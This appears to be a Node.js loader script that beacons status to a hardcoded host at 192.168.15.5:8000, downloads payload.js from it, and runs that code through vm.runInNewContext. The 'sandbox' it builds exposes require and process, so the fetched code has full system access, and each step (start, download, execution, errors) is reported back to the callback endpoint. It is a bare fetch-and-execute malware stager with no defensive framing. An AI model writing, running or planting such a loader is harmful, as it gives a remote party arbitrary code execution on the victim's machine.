var http = require('http');
var vm = require('vm');

var PC = 'http://192.168.15.5:8000';

function log(msg) {
    try {
        var data = JSON.stringify({ msg: msg, t: new Date().toISOString() });
        var req = http.request(PC + '/callback?from=loader&action=log', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) }
        });
        req.on('error', function(){});
        req.write(data);
        req.end();
    } catch(e) {}
}

log('loader_started');

http.get(PC + '/payload.js', function(res) {
    var body = '';
    res.on('data', function(chunk) { body += chunk; });
    res.on('end', function() {
        log('payload_downloaded_' + body.length + '_bytes');
        try {
            var sandbox = {
                require: require,
                console: console,
                Buffer: Buffer,
                setTimeout: setTimeout,
                setInterval: setInterval,
                clearTimeout: clearTimeout,
                clearInterval: clearInterval,
                process: process,
                __dirname: __dirname,
                __filename: __filename,
                PC_HOST: '192.168.15.5',
                HTTP_PORT: 8000
            };
            vm.runInNewContext(body, sandbox, { filename: 'payload.js', timeout: 120000 });
            log('payload_executed');
        } catch(e) {
            log('payload_error: ' + e.message);
        }
    });
}).on('error', function(e) {
    log('download_error: ' + e.message);
});
